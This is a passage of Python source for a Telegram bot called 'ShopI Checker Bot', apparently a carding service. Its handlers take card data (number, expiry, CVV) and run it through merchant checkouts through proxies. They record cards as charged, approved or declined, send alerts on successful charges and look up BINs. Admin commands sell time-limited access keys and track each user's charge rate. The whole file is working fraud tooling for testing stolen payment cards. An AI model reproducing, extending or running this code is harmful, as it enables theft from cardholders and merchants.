                    or result.get("redirect_url")
                    or checkout_url
                )
                merchant_info = {
                    "store":   result.get("merchant", "Unknown"),
                    "product": result.get("product", "Unknown"),
                    "amount":  result.get("price_display", "-"),
                    "url":     site_url,
                }
            if status == "charged":
                asyncio.create_task(send_charge_notify(
                    card_str,
                    update.effective_user.username or "",
                    uid,
                    result,
                ))

        done_results.append({
            "idx": idx, "card": card,
            "result": result, "status": status,
        })

    # Final update — all results, no "Checking…" placeholder
    try:
        await wait_msg.edit_text(
            build_box(done_results, None, None, ch, ap, dc, finished=True, merchant=merchant_info),
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        pass


async def cmd_check(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return

    if not ctx.args:
        await update.message.reply_html(
            "❌ <b>Usage:</b> <code>/check &lt;card&gt;</code>\n"
            "Format: <code>number|mm|yyyy|cvv</code>"
        )
        return

    card_str = ctx.args[0]
    card = parse_co_card(card_str)
    if not card:
        await update.message.reply_html(
            "❌ <b>Invalid card format.</b>\n"
            "Use: <code>number|mm|yyyy|cvv</code>"
        )
        return

    bin6 = card["cc"][:6]
    wait = await update.message.reply_html(
        f"🔍 Looking up BIN <code>{bin6}</code>..."
    )

    try:
        info = await asyncio.to_thread(bin_lookup, bin6)
    except Exception as exc:
        await wait.edit_text(
            f"❌ BIN lookup error: <code>{esc(str(exc)[:200])}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    masked = f"{card['cc'][:6]}••••••{card['cc'][-4:]}"
    await wait.edit_text(
        f"╔══════════════════════════╗\n"
        f"║  🔍  B I N  L O O K U P ║\n"
        f"╚══════════════════════════╝\n\n"
        f"<b>💳 Card    :</b> <code>{masked}</code>\n"
        f"<b>📅 Expiry  :</b> {card['mm']}/{card['yy']}\n\n"
        f"<b>━━━ BIN Details ━━━</b>\n"
        f"<b>🏦 Bank    :</b> {esc(info.get('bank','Unknown'))}\n"
        f"<b>🃏 Brand   :</b> {esc(info.get('brand','Unknown'))}\n"
        f"<b>📋 Type    :</b> {esc(info.get('type','Unknown'))}\n"
        f"<b>⭐ Level   :</b> {esc(info.get('level','Unknown'))}\n"
        f"<b>🌍 Country :</b> {esc(info.get('country','Unknown'))}",
        parse_mode=ParseMode.HTML,
    )


# ═══════════════════════════════════════════════════════════════════════════════
#  ADMIN COMMANDS
# ═══════════════════════════════════════════════════════════════════════════════

async def cmd_auth(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    if len(ctx.args) < 2:
        await update.message.reply_html(
            "❌ <b>Usage:</b> <code>/auth &lt;user_id&gt; &lt;days&gt;</code>"
        )
        return

    try:
        target_id = int(ctx.args[0])
        days      = int(ctx.args[1])
    except ValueError:
        await update.message.reply_html("❌ <b>Invalid args.</b> Provide numeric user_id and days.")
        return

    try:
        chat      = await ctx.bot.get_chat(target_id)
        fname     = chat.first_name or str(target_id)
        uname     = chat.username or ""
    except Exception:
        fname, uname = str(target_id), ""

    expires_at = db.upsert_user(target_id, uname, fname, days, update.effective_user.id)
    exp_str    = datetime.fromisoformat(expires_at).strftime("%Y-%m-%d %H:%M UTC")

    await update.message.reply_html(
        f"✅ <b>User Authorized</b>\n\n"
        f"<b>🆔 ID      :</b> <code>{target_id}</code>\n"
        f"<b>👤 Name    :</b> {esc(fname)}\n"
        f"<b>⏳ Days    :</b> {days}\n"
        f"<b>📅 Expires :</b> {exp_str}"
    )

    try:
        await ctx.bot.send_message(
            target_id,
            f"╔══════════════════════╗\n"
            f"║  ✅  AUTHORIZED!     ║\n"
            f"╚══════════════════════╝\n\n"
            f"<b>⏳ Duration :</b> {days} days\n"
            f"<b>📅 Expires  :</b> {exp_str}\n\n"
            f"Use /cmds to see available commands.",
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        pass


async def cmd_deauth(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    if not ctx.args:
        await update.message.reply_html("❌ <b>Usage:</b> <code>/deauth &lt;user_id&gt;</code>")
        return

    try:
        target_id = int(ctx.args[0])
    except ValueError:
        await update.message.reply_html("❌ Invalid user_id.")
        return

    db.deauth_user(target_id)
    await update.message.reply_html(
        f"🔴 <b>User Deauthorized</b>\n"
        f"<b>🆔 ID :</b> <code>{target_id}</code>"
    )
    try:
        await ctx.bot.send_message(
            target_id,
            "🔴 <b>Your access has been revoked.</b>\n"
            "Contact the administrator for reauthorization.",
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        pass


async def cmd_adddays(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    if len(ctx.args) < 2:
        await update.message.reply_html(
            "❌ <b>Usage:</b> <code>/adddays &lt;user_id&gt; &lt;days&gt;</code>"
        )
        return

    try:
        target_id = int(ctx.args[0])
        days      = int(ctx.args[1])
    except ValueError:
        await update.message.reply_html("❌ Invalid args.")
        return

    if db.add_days(target_id, days):
        await update.message.reply_html(
            f"✅ Added <b>{days} days</b> to <code>{target_id}</code>"
        )
        try:
            await ctx.bot.send_message(
                target_id,
                f"⚡ <b>{days} days</b> have been added to your account!",
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass
    else:
        await update.message.reply_html("❌ User not found in database.")


async def cmd_genkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    days = 30
    if ctx.args:
        try:
            days = int(ctx.args[0])
        except ValueError:
            await update.message.reply_html("❌ Invalid days value.")
            return

    key = db.create_key(days, update.effective_user.id)
    exp = (datetime.utcnow() + timedelta(days=days)).strftime("%Y-%m-%d")

    await update.message.reply_html(
        f"╔══════════════════════════╗\n"
        f"║  🔑  KEY GENERATED       ║\n"
        f"╚══════════════════════════╝\n\n"
        f"<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>\n"
        f"<code>{key}</code>\n"
        f"<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>\n\n"
        f"<b>⏳ Valid for :</b> {days} days\n"
        f"<b>📅 Expires  :</b> {exp}\n"
        f"<b>🔒 Status   :</b> Unused\n\n"
        f"<i>Share this key with the user to activate their account.</i>"
    )


async def cmd_delkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    if not ctx.args:
        await update.message.reply_html("❌ <b>Usage:</b> <code>/delkey &lt;KEY&gt;</code>")
        return
    key_val = ctx.args[0].upper()
    if db.delete_key(key_val):
        await update.message.reply_html(f"✅ Key <code>{esc(key_val)}</code> deleted.")
    else:
        await update.message.reply_html("❌ Key not found or already used (cannot delete).")


async def cmd_keys(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    keys = db.get_all_keys()
    if not keys:
        await update.message.reply_html("📭 No keys have been generated yet.")
        return

    lines = [
        f"╔══════════════════════════╗\n"
        f"║  🔑  ALL KEYS ({len(keys)})        ║\n"
        f"╚══════════════════════════╝\n"
    ]
    for k in keys[:20]:
        if k["used_by"]:
            badge = f"✅ Used by <code>{k['used_by']}</code>"
        else:
            badge = "🔒 Unused"
        lines.append(
            f"<code>{esc(k['key_value'])}</code>\n"
            f"  ⏳ {k['days']}d | {badge} | {(k['created_at'] or '')[:10]}\n"
        )
    if len(keys) > 20:
        lines.append(f"\n<i>Showing 20 of {len(keys)} keys.</i>")

    await update.message.reply_html("\n".join(lines))


async def cmd_users(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    users = db.get_all_users()
    if not users:
        await update.message.reply_html("📭 No users in the database yet.")
        return

    lines = [
        f"╔══════════════════════════╗\n"
        f"║  👥  ALL USERS ({len(users)})       ║\n"
        f"╚══════════════════════════╝\n"
    ]
    for u in users[:15]:
        badge = status_badge(u)
        total = u["checks_done"] or 0
        lines.append(
            f"<b>🆔 {u['user_id']}</b> — {esc(u['first_name'] or 'Unknown')}\n"
            f"  {badge} | {days_left(u['expires_at'])} | 🔢 {total} checks\n"
        )
    if len(users) > 15:
        lines.append(f"\n<i>...and {len(users)-15} more. Use /status &lt;uid&gt;.</i>")

    await update.message.reply_html("\n".join(lines))


async def cmd_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    if not ctx.args:
        await update.message.reply_html("❌ <b>Usage:</b> <code>/status &lt;user_id&gt;</code>")
        return

    try:
        target_id = int(ctx.args[0])
    except ValueError:
        await update.message.reply_html("❌ Invalid user_id.")
        return

    row = db.get_user(target_id)
    if not row:
        await update.message.reply_html("❌ User not found in database.")
        return

    total    = row["checks_done"] or 0
    charged  = row["charged"]     or 0
    approved = row["approved"]    or 0
    declined = row["declined"]    or 0
    rate     = f"{charged/total*100:.1f}%" if total else "—"

    await update.message.reply_html(
        f"╔══════════════════════════╗\n"
        f"║  📊  USER STATUS REPORT  ║\n"
        f"╚══════════════════════════╝\n\n"
        f"<b>🆔 User ID    :</b> <code>{row['user_id']}</code>\n"
        f"<b>👤 Name       :</b> {esc(row['first_name'] or 'Unknown')}\n"
        f"<b>🔖 Username   :</b> @{esc(row['username'] or 'N/A')}\n\n"
        f"<b>━━━ 🔐 Access ━━━</b>\n"
        f"<b>📊 Status     :</b> {status_badge(row)}\n"
        f"<b>⏳ Expires    :</b> {days_left(row['expires_at'])}\n"
        f"<b>📅 Joined     :</b> {(row['created_at'] or '')[:10]}\n"
        f"<b>🔑 Key Used   :</b> <code>{esc(row['key_used'] or 'Direct')}</code>\n"
        f"<b>👮 Authed By  :</b> <code>{row['authorized_by'] or '—'}</code>\n\n"
        f"<b>━━━ 📈 Statistics ━━━</b>\n"
        f"<b>🔢 Total      :</b> {total}\n"
        f"<b>💚 Charged    :</b> {charged}\n"
        f"<b>🟡 Approved   :</b> {approved}\n"
        f"<b>🔴 Declined   :</b> {declined}\n"
        f"<b>📊 Charge Rate:</b> {rate}\n\n"
        f"<b>🌐 Proxy      :</b> <code>{esc(row['proxy'] or 'Not set')}</code>"
    )


async def cmd_broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return

    if not ctx.args:
        await update.message.reply_html(
            "❌ <b>Usage:</b> <code>/broadcast &lt;message&gt;</code>"
        )
        return

    text  = " ".join(ctx.args)
    users = db.get_all_users()
    status_msg = await update.message.reply_html(
        f"📡 <b>Broadcasting to {len(users)} users...</b>"
    )

    sent = failed = 0
    for u in users:
        try:
            await ctx.bot.send_message(
                u["user_id"],
                f"📢 <b>Announcement</b>\n\n{esc(text)}",
                parse_mode=ParseMode.HTML,
            )
            sent += 1
        except Exception:
            failed += 1
        await asyncio.sleep(0.05)

    await status_msg.edit_text(
        f"📡 <b>Broadcast Complete</b>\n\n"
        f"✅ Delivered : {sent}\n"
        f"❌ Failed    : {failed}",
        parse_mode=ParseMode.HTML,
    )


# ═══════════════════════════════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════════════════════════════

async def cmd_chatid(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat = update.effective_chat
    await update.message.reply_html(
        f"<b>Chat ID:</b> <code>{chat.id}</code>\n"
        f"<b>Title  :</b> {html.escape(chat.title or 'N/A')}\n"
        f"<b>Type   :</b> {chat.type}"
    )


def main() -> None:
    app = Application.builder().token(BOT_TOKEN).build()

    # User commands
    app.add_handler(CommandHandler("chatid",   cmd_chatid))
    app.add_handler(CommandHandler("start",    cmd_start))
    app.add_handler(CommandHandler(["cmds", "help", "commands"], cmd_cmds))
    app.add_handler(CommandHandler("me",       cmd_me))
    app.add_handler(CommandHandler("setproxy",   cmd_setproxy))
    app.add_handler(CommandHandler("checkproxy", cmd_checkproxy))
    app.add_handler(CommandHandler("delproxy",   cmd_delproxy))
    app.add_handler(CommandHandler("hit",        cmd_hit))
    app.add_handler(CommandHandler("mhit",       cmd_mhit))
    app.add_handler(CommandHandler("check",      cmd_check))

    # Admin commands
    app.add_handler(CommandHandler("auth",      cmd_auth))
    app.add_handler(CommandHandler("deauth",    cmd_deauth))
    app.add_handler(CommandHandler("adddays",   cmd_adddays))
    app.add_handler(CommandHandler("genkey",    cmd_genkey))
    app.add_handler(CommandHandler("delkey",    cmd_delkey))
    app.add_handler(CommandHandler("keys",      cmd_keys))
    app.add_handler(CommandHandler("users",     cmd_users))
    app.add_handler(CommandHandler("status",    cmd_status))
    app.add_handler(CommandHandler("broadcast", cmd_broadcast))

    print("✅ ShopI Checker Bot is online.")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
